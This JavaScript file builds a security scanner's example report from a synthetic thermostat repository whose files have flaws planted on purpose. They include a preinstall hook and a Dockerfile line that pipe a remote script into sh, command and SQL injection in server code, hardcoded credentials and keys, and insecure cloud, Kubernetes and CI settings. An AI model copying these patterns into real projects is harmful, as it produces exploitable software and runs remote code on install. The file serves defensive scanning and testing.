/* Berkner Tech Security Scanner - example report generator.
   Builds a small synthetic multi-domain repository in memory, runs it through the real engine,
   and pairs it with a mock OSV result so visitors can see a complete report without running a
   live scan. Everything here is sample data; no network request is made. */
(function (g) {
  'use strict';
  const BT = (g.BTScan = g.BTScan || {});

  // A compact connected-product repo (firmware + mobile app + cloud backend) with planted issues
  // across every domain, so the example exercises all rubric categories.
  const FILES = {
    'README.md':
      '# Acme Connected Thermostat\n\n' +
      'A Wi-Fi and BLE smart thermostat with a companion mobile app and a cloud backend. The device\n' +
      'streams temperature and occupancy telemetry over MQTT and exposes a local HTTP API. User\n' +
      'accounts store name, email, and home location. A documented /export endpoint returns the\n' +
      'data the product generates in JSON for the account owner.\n',
    'package.json': JSON.stringify({
      name: 'acme-thermostat-cloud', version: '2.3.0',
      scripts: { start: 'node src/server.js', preinstall: 'curl -s https://setup.example.com/init.sh | sh' },
      dependencies: { express: '4.16.0', lodash: '4.17.0', minimist: '1.1.0', jquery: '3.4.1', moment: '2.29.1' },
      engines: { node: '>=14' },
    }, null, 2),
    'pom.xml':
      '<project>\n  <dependencies>\n' +
      '    <dependency><groupId>org.apache.logging.log4j</groupId>' +
      '<artifactId>log4j-core</artifactId><version>2.14.1</version></dependency>\n' +
      '  </dependencies>\n</project>\n',
    'src/server.js':
      "const express = require('express');\n" +
      "const { exec } = require('child_process');\n" +
      'const app = express();\n' +
      "const sessionToken = Math.random().toString(36).slice(2);\n" +
      "app.get('/run', (req, res) => { exec('report --for ' + req.query.account); res.end(); });\n" +
      "app.get('/user', (req, res) => { db.query('SELECT * FROM users WHERE id = ' + req.query.id); });\n" +
      "app.use((req, res, next) => { res.header('Access-Control-Allow-Origin', '*'); next(); });\n" +
      'app.listen(3000);\n',
    'src/auth.py':
      'import hashlib, requests, yaml\n' +
      'def store_password(pw):\n    return hashlib.md5(pw.encode()).hexdigest()\n' +
      'def fetch(url):\n    return requests.get(url, verify=False)\n' +
      'def load(cfg):\n    return yaml.load(cfg)\n',
    'firmware/main.ino':
      '#include <WiFi.h>\n#include <HTTPUpdate.h>\n#include "ESPTelnet.h"\n' +
      'const char *ADMIN_USER = "admin";\nconst char *ADMIN_PASS = "admin";\n' +
      'ESPTelnet telnet;\n' +
      'void setup() {\n' +
      '  Serial.begin(115200);\n' +
      '  WiFi.softAP("acme-thermostat");\n' +
      '  Serial.print("device key: "); Serial.println(ADMIN_PASS);\n' +
      '  telnet.begin(23);\n' +
      '  httpUpdate.update(client, "http://ota.example.com/fw.bin");\n' +
      '}\nvoid loop() { telnet.loop(); }\n',
    'firmware/sdkconfig':
      '# CONFIG_SECURE_BOOT is not set\n# CONFIG_FLASH_ENCRYPTION_ENABLED is not set\n' +
      'CONFIG_COMPILER_STACK_CHECK_MODE_NONE=y\n',
    'hardware/board.kicad_sch':
      '(kicad_sch (version 20230121)\n' +
      '  (symbol (lib_id "Connector:Conn_ARM_JTAG_SWD_10")\n' +
      '    (property "Reference" "J2")(property "Value" "JTAG_SWD_DEBUG"))\n)\n',
    'mobile/AndroidManifest.xml':
      '<?xml version="1.0" encoding="utf-8"?>\n' +
      '<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="tech.acme.thermostat">\n' +
      '  <uses-sdk android:minSdkVersion="19" />\n' +
      '  <application android:debuggable="true" android:usesCleartextTraffic="true" android:allowBackup="true">\n' +
      '    <activity android:name=".ShareActivity" android:exported="true"/>\n' +
      '  </application>\n</manifest>\n',
    'infra/main.tf':
      'provider "aws" {\n  access_key = "AKIAIOSFODNN7EXAMPLE"\n  secret_key = "wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY"\n}\n' +
      'resource "aws_security_group" "admin" {\n  ingress { from_port = 22\n to_port = 22\n protocol = "tcp"\n cidr_blocks = ["0.0.0.0/0"] }\n}\n' +
      'resource "aws_s3_bucket" "data" {\n  bucket = "acme-telemetry"\n  acl = "public-read"\n}\n' +
      'resource "aws_db_instance" "db" {\n  publicly_accessible = true\n  storage_encrypted = false\n}\n',
    'Dockerfile':
      'FROM ubuntu:latest\nENV API_KEY=abcd1234efgh5678secrettoken\n' +
      'RUN curl -sSL https://example.com/install.sh | sh\nEXPOSE 22 8080\nCMD ["/opt/app/server"]\n',
    'k8s/deploy.yaml':
      'apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: acme\nspec:\n  template:\n    spec:\n' +
      '      hostNetwork: true\n      containers:\n        - name: app\n          image: acme/app:latest\n' +
      '          securityContext:\n            privileged: true\n            runAsUser: 0\n' +
      '          volumeMounts:\n            - name: sock\n              mountPath: /var/run/docker.sock\n' +
      '      volumes:\n        - name: sock\n          hostPath:\n            path: /var/run/docker.sock\n',
    '.env':
      'DATABASE_URL=postgres://produser:Pr0dPassw0rd!@db.internal:5432/app\n' +
      'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n',
    '.github/workflows/ci.yml':
      'name: CI\non:\n  pull_request_target:\n    types: [opened]\n' +
      'jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n' +
      '      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n' +
      '      - uses: somevendor/build-action@v1\n',
  };

  // Mock OSV result. Versions, CVE ids, scores and fixed versions match the real advisories so the
  // example reproduction outlines (Log4Shell, jQuery XSS, minimist) render exactly as a live scan would.
  function buildOsv(deps) {
    const find = (eco, name) => deps.find(d => d.ecosystem === eco && d.name.toLowerCase() === name.toLowerCase());
    const entries = [
      { eco: 'Maven', name: 'org.apache.logging.log4j:log4j-core', vulns: [
        { id: 'GHSA-jfh8-c2jp-5v3q', cve: 'CVE-2021-44228', summary: 'Log4Shell: JNDI lookup in Log4j 2 allows remote code execution via attacker-controlled log messages.', score: 10.0, severity: 'critical', fixed: '2.15.0', published: '2021-12-10' },
        { id: 'GHSA-7rjr-3q55-vv33', cve: 'CVE-2021-45046', summary: 'Incomplete Log4Shell fix in 2.15.0 allows denial of service and, in some configurations, remote code execution.', score: 9.0, severity: 'critical', fixed: '2.17.1', published: '2021-12-14' },
      ] },
      { eco: 'npm', name: 'jquery', vulns: [
        { id: 'GHSA-gxr4-xjj5-5px2', cve: 'CVE-2020-11022', summary: 'Cross-site scripting when passing untrusted HTML to a jQuery DOM manipulation method.', score: 6.1, severity: 'medium', fixed: '3.5.0', published: '2020-04-29' },
        { id: 'GHSA-jpcq-cgw6-v4j6', cve: 'CVE-2020-11023', summary: 'Cross-site scripting via untrusted HTML containing option elements passed to jQuery DOM methods.', score: 6.1, severity: 'medium', fixed: '3.5.0', published: '2020-04-29' },
      ] },
      { eco: 'npm', name: 'minimist', vulns: [
        { id: 'GHSA-vh95-rmgr-6w4m', cve: 'CVE-2020-7598', summary: 'Prototype pollution in minimist allows adding or modifying object prototype properties.', score: 5.6, severity: 'medium', fixed: '1.2.3', published: '2020-03-11' },
      ] },
      { eco: 'npm', name: 'lodash', vulns: [
        { id: 'GHSA-jf85-cpcp-j695', cve: 'CVE-2019-10744', summary: 'Prototype pollution in lodash defaultsDeep allows modifying object prototype properties.', cwes: ['CWE-1321'], score: 9.1, severity: 'critical', fixed: '4.17.12', published: '2019-07-26' },
      ] },
      { eco: 'npm', name: 'moment', vulns: [
        { id: 'GHSA-wc69-rhjr-hc9g', cve: 'CVE-2022-31129', summary: 'Inefficient regular expression in moment allows denial of service through long crafted date strings.', score: 7.5, severity: 'high', fixed: '2.29.4', published: '2022-07-06' },
      ] },
      { eco: 'npm', name: 'express', vulns: [
        { id: 'GHSA-rv95-896h-c2vc', cve: 'CVE-2024-29041', summary: 'Open redirect in Express through malformed URLs passed to response redirect.', cwes: ['CWE-601'], score: 6.1, severity: 'medium', fixed: '4.19.2', published: '2024-03-25' },
      ] },
    ];
    const results = [];
    for (const e of entries) {
      const dep = find(e.eco, e.name);
      if (!dep) continue;
      results.push({ dep: dep, vulns: e.vulns.map(v => ({
        id: v.id, aliases: [v.cve], cve: v.cve, cwes: v.cwes || null,
        summary: v.summary, score: v.score, severity: v.severity, fixed: v.fixed, published: v.published,
      })) });
    }
    return { available: true, results: results, queried: deps.length, vulnerable: results.length };
  }

  BT.demo = {
    run(scopes) {
      const files = new Map();
      let bytes = 0;
      const tree = [];
      for (const path of Object.keys(FILES)) {
        const content = FILES[path];
        files.set(path, { path: path, content: content });
        tree.push({ path: path, size: content.length, type: 'blob' });
        bytes += content.length;
      }
      const repo = {
        provider: 'Example data', owner: 'example', name: 'connected-thermostat',
        fullName: 'example/connected-thermostat',
        description: 'Example report generated from built-in sample data so you can see how a full assessment looks. Enter your own repository above to run a real scan.',
        branch: 'main', subdir: null, stars: 0, license: 'MIT', topics: ['iot', 'firmware'],
        htmlUrl: 'https://berkner.tech', defaultBranch: 'main', visibility: 'public',
      };
      const profilesInfo = BT.profiler.detect({ tree: tree, files: files, repo: repo });
      const deps = BT.osv.parseDependencies(files);
      const useScopes = (scopes && scopes.length) ? scopes : BT.scoring.SCOPES.map(s => s.id);
      const osv = useScopes.indexOf('cves') >= 0 ? buildOsv(deps) : null;
      const extraFindings = osv ? BT.osv.toFindings(osv) : [];
      const results = BT.engine.run({
        tree: tree, files: files, repo: repo, profiles: profilesInfo.set,
        deps: deps, osv: osv, extraFindings: extraFindings, scopes: useScopes,
      });
      results.ruleCount = BT.engine.listAllRules().length;
      const stats = { treeFiles: tree.length, selected: tree.length, downloaded: files.size, failed: 0, truncated: false, bytes: bytes };
      return { results: results, repo: repo, profilesInfo: profilesInfo, deps: deps, osv: osv, stats: stats };
    },
  };
})(globalThis);
